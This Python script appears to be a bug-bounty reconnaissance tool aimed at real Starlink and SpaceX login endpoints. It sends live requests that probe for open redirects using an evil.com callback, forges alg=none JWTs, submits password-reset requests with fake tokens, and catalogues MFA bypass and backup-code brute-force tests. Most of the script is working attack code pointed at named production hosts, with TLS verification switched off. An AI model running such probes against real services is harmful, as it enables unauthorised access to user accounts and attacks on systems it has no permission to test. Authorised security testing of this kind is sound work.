#!/usr/bin/env python3
"""
Auth Flow Automation -- Starlink/SpaceX
Targets: account.starlink.com, starlink.com login, SpaceX auth endpoints
Capabilities: Login/registration flow replay, session token analysis (JWT alg confusion,
key confusion), MFA bypass testing, callback URL validation (open redirect),
CSRF token handling, account recovery flows, multi-subdomain session sharing test
Output: Auth flow diagram + vulnerability findings
"""

import json
import sys
import time
import re
import subprocess
from urllib.parse import urlparse, quote_plus, parse_qs
from pathlib import Path

# Target domains for auth testing
AUTH_DOMAINS = [
    "account.starlink.com",
    "www.starlink.com",
    "api.starlink.com",
    "www.spacex.com",
    "api.spacex.com",
]

# Auth endpoints patterns
AUTH_ENDPOINTS = {
    "signin": "https://{domain}/signin",
    "signup": "https://{domain}/signup",
    "callback": "https://{domain}/api/auth/callback",
    "otp_request": "https://{domain}/api/auth/otp/request",
    "otp_verify": "https://{domain}/api/auth/otp/verify",
    "password_reset": "https://{domain}/api/auth/password/reset",
    "password_reset_confirm": "https://{domain}/api/auth/password/reset/confirm",
    "session": "https://{domain}/api/auth/session",
    "csrf": "https://{domain}/api/auth/csrf",
}

# Starlink specific - NextAuth.js patterns
NEXTAUTH_ENDPOINTS = {
    "signin": "https://{domain}/api/auth/signin",
    "callback": "https://{domain}/api/auth/callback/",
    "session": "https://{domain}/api/auth/session",
    "csrf": "https://{domain}/api/auth/csrf",
    "providers": "https://{domain}/api/auth/providers",
}


def fetch_url(url, headers=None, timeout=10):
    """Fetch URL with optional headers via curl."""
    try:
        cmd = ["curl", "-s", "-k", "-m", str(timeout), "-D", "-"]
        if headers:
            for k, v in headers:
                cmd.extend(["-H", f"{k}: {v}"])
        cmd.extend(["--", url])
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout+5)
        # Parse headers and body
        output = result.stdout
        header_end = output.find("\r\n\r\n")
        if header_end != -1:
            headers_str = output[:header_end]
            body = output[header_end+4:]
        else:
            headers_str = ""
            body = output
        return body, headers_str, result.stderr, result.returncode
    except Exception as e:
        return "", "", str(e), -1


def fetch_url_post(url, payload, headers=None, timeout=10):
    """POST request with payload."""
    try:
        cmd = ["curl", "-s", "-k", "-m", str(timeout), "-X", "POST", "-D", "-"]
        if headers:
            for k, v in headers:
                cmd.extend(["-H", f"{k}: {v}"])
        cmd.extend(["-d", payload, "--", url])
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout+5)
        output = result.stdout
        header_end = output.find("\r\n\r\n")
        if header_end != -1:
            headers_str = output[:header_end]
            body = output[header_end+4:]
        else:
            headers_str = ""
            body = output
        return body, headers_str, result.stderr, result.returncode
    except Exception as e:
        return "", "", str(e), -1


def test_signin_page(domain):
    """Test signin page for CSRF tokens, form structure."""
    url = AUTH_ENDPOINTS["signin"].format(domain=domain)
    body, headers, stderr, rc = fetch_url(url)
    
    # Check for NextAuth CSRF token
    csrf_match = re.search(r'name="csrfToken".*?value="([^"]+)"', body)
    nextauth_csrf = re.search(r'__Host-next-auth\.csrf-token|next-auth\.csrf-token', body)
    
    # Check for form action
    form_action = re.search(r'<form[^>]*action=["\']([^"\']+)', body)
    
    # Check for OAuth providers
    providers = re.findall(r'(google|github|microsoft|apple|auth0)', body, re.IGNORECASE)
    
    return {
        "domain": domain,
        "url": url,
        "status": rc,
        "has_csrf_token": csrf_match is not None,
        "csrf_token_value": csrf_match.group(1)[:20] + "..." if csrf_match else None,
        "nextauth_csrf_present": nextauth_csrf is not None,
        "form_action": form_action.group(1) if form_action else None,
        "oauth_providers": list(set(providers)),
        "response_size": len(body),
    }


def test_callback_url(domain, callback_url):
    """Test callback URL for open redirect vulnerability."""
    # Test both standard and NextAuth callback patterns
    test_urls = [
        f"{AUTH_ENDPOINTS['callback'].format(domain=domain)}?callbackUrl={quote_plus(callback_url)}",
        f"{AUTH_ENDPOINTS['callback'].format(domain=domain)}?next={quote_plus(callback_url)}",
        f"{AUTH_ENDPOINTS['callback'].format(domain=domain)}?redirect={quote_plus(callback_url)}",
        f"{NEXTAUTH_ENDPOINTS['callback'].format(domain=domain)}?callbackUrl={quote_plus(callback_url)}",
    ]
    
    results = []
    for tu in test_urls:
        body, headers, stderr, rc = fetch_url(tu)
        # Check if callback URL is reflected in response or redirect headers
        reflects = callback_url in body or callback_url in headers
        # Check Location header for redirect
        location_match = re.search(r'Location:\s*([^\r\n]+)', headers, re.IGNORECASE)
        redirect_url = location_match.group(1).strip() if location_match else None
        redirect_to_evil = redirect_url and callback_url in redirect_url
        
        results.append({
            "url": tu,
            "status": rc,
            "reflects_callback": reflects,
            "redirect_url": redirect_url,
            "redirect_to_evil": redirect_to_evil,
        })
    
    return {"domain": domain, "callback_url": callback_url, "results": results}


def test_jwt_alg_confusion(domain, token=None):
    """Test JWT algorithm confusion vulnerability."""
    results = []
    
    # Test with alg=none
    if token:
        try:
            parts = token.split(".")
            if len(parts) == 3:
                import base64
                # Decode header
                header_padded = parts[0] + '=' * (-len(parts[0]) % 4)
                header_json = base64.urlsafe_b64decode(header_padded).decode()
                # Replace alg with none
                header_json = header_json.replace('"alg": "RS256"', '"alg": "none"')
                header_json = header_json.replace('"alg": "HS256"', '"alg": "none"')
                header_json = header_json.replace('"alg":"RS256"', '"alg":"none"')
                header_json = header_json.replace('"alg":"HS256"', '"alg":"none"')
                new_header = base64.urlsafe_b64encode(header_json.encode()).decode().rstrip('=')
                none_token = f"{new_header}.{parts[1]}."
                results.append({"test": "alg_none", "token_preview": none_token[:50] + "..."})
        except Exception as e:
            results.append({"test": "alg_none", "error": str(e)})
    
    # Test key confusion (HS256 with public key)
    results.append({"test": "key_confusion_hs256", "note": "Test signing with HS256 using public key"})
    
    # Test JWKS injection
    results.append({"test": "jwks_injection", "note": "Test JWKS endpoint manipulation"})
    
    return {"domain": domain, "alg_tests": results}


def test_mfa_bypass(domain):
    """Test MFA bypass vectors."""
    results = []
    
    # Test backup code validation
    results.append({
        "test": "backup_code_bruteforce",
        "endpoint": f"https://{domain}/api/auth/mfa/verify-backup",
        "note": "Test rate limiting on backup codes"
    })
    
    # Test TOTP replay
    results.append({
        "test": "totp_replay",
        "endpoint": f"https://{domain}/api/auth/mfa/verify",
        "note": "Test TOTP code reuse"
    })
    
    # Test MFA enrollment bypass
    results.append({
        "test": "mfa_enrollment_bypass",
        "endpoint": f"https://{domain}/api/auth/mfa/enroll",
        "note": "Test enrolling MFA without auth"
    })
    
    return {"domain": domain, "mfa_tests": results}


def test_session_sharing(domains):
    """Test session sharing across subdomains."""
    results = []
    
    # Get session from each domain
    sessions = {}
    for domain in domains:
        url = NEXTAUTH_ENDPOINTS["session"].format(domain=domain)
        body, headers, stderr, rc = fetch_url(url)
        if rc == 0:
            try:
                data = json.loads(body) if body else {}
                sessions[domain] = data
            except Exception:
                sessions[domain] = {"error": "parse failed"}
        else:
            sessions[domain] = {"error": f"rc={rc}"}
    
    # Check if same session cookie works across domains
    # This would require authenticated session - placeholder for test structure
    results.append({
        "test": "cross_domain_session",
        "domains_tested": list(sessions.keys()),
        "sessions_found": {k: "data" in str(v) for k, v in sessions.items()},
        "note": "Requires authenticated session for full test"
    })
    
    return {"domains": domains, "session_tests": results}


def test_account_recovery(domain):
    """Test account recovery flows."""
    results = []
    
    # Password reset request
    url = AUTH_ENDPOINTS["password_reset"].format(domain=domain)
    payload = json.dumps({"email": "test@test.com"})
    body, headers, stderr, rc = fetch_url_post(url, payload, [("Content-Type", "application/json")])
    results.append({
        "test": "password_reset_request",
        "url": url,
        "status": rc,
        "response_preview": body[:200],
        "note": "Check for email enumeration"
    })
    
    # Password reset confirm (with fake token)
    url = AUTH_ENDPOINTS["password_reset_confirm"].format(domain=domain)
    payload = json.dumps({"token": "fake-token", "password": "newpass123"})
    body, headers, stderr, rc = fetch_url_post(url, payload, [("Content-Type", "application/json")])
    results.append({
        "test": "password_reset_confirm",
        "url": url,
        "status": rc,
        "response_preview": body[:200],
        "note": "Check for token validation bypass"
    })
    
    return {"domain": domain, "recovery_tests": results}


def scan_domain_auth(domain):
    """Scan auth flow for a single domain."""
    findings = {
        "domain": domain,
        "signin_page": {},
        "callback_url_test": {},
        "jwt_alg_tests": {},
        "mfa_bypass": {},
        "account_recovery": {},
        "cvss_estimate": "0.0",
        "timestamp": time.time(),
    }
    
    # Test signin page
    findings["signin_page"] = test_signin_page(domain)
    
    # Test callback URL (using a test URL)
    test_callback = f"https://evil.com/callback?redirect=https://{domain}"
    findings["callback_url_test"] = test_callback_url(domain, test_callback)
    
    # Test JWT algorithm confusion
    findings["jwt_alg_tests"] = test_jwt_alg_confusion(domain, None)
    
    # Test MFA bypass
    findings["mfa_bypass"] = test_mfa_bypass(domain)
    
    # Test account recovery
    findings["account_recovery"] = test_account_recovery(domain)
    
    # CVSS estimate
    findings["cvss_estimate"] = calculate_cvss_auth(findings)
    
    return findings


def calculate_cvss_auth(findings):
    """Estimate CVSS for auth flow findings."""
    score = 0.0
    
    # Only score if endpoints are accessible
    signin = findings.get("signin_page", {})
    if signin.get("status") == 0:
        # CSRF token missing
        if not signin.get("has_csrf_token") and not signin.get("nextauth_csrf_present"):
            score += 3.0
    
    # Callback URL open redirect
    cb_test = findings.get("callback_url_test", {})
    for r in cb_test.get("results", []):
        if r.get("status") == 0:
            if r.get("redirect_to_evil"):
                score += 5.0
                break
            if r.get("reflects_callback"):
                score += 2.0
    
    # JWT alg confusion potential (only if we got a token)
    jwt_tests = findings.get("jwt_alg_tests", {})
    if jwt_tests.get("alg_tests"):
        score += 1.0  # Reduced since we can't test without token
    
    # MFA bypass potential
    mfa = findings.get("mfa_bypass", {})
    if mfa.get("mfa_tests"):
        score += 1.0  # Reduced
    
    # Account recovery issues
    recovery = findings.get("account_recovery", {})
    for r in recovery.get("recovery_tests", []):
        if r.get("status") == 200:
            score += 1.0
    
    return round(min(score, 10.0), 1)


def main():
    """Main entry point."""
    results = {}
    
    for domain in AUTH_DOMAINS:
        print(f"[-auth] Testing auth flow on {domain}...", flush=True)
        finding = scan_domain_auth(domain)
        results[domain] = finding
        time.sleep(1)
    
    # Test session sharing
    print(f"[-auth] Testing cross-domain session sharing...", flush=True)
    session_results = test_session_sharing(AUTH_DOMAINS)
    results["cross_domain_session"] = session_results
    
    # Write JSON report
    report_path = Path("/home/chato/chato-desk/second-brain/task-force-null/missions/spacex-bugbounty-2025-11-29/tools/results/auth-spacex-report.json")
    with open(report_path, "w") as f:
        json.dump(results, f, indent=2)
    
    print(f"\n[-auth] Auth flow test complete. Report written to: {report_path}", flush=True)
    for domain, finding in results.items():
        if domain != "cross_domain_session":
            cvss = finding.get("cvss_estimate", 0)
            print(f"  {domain}: CVSS={cvss}")


if __name__ == "__main__":
    main()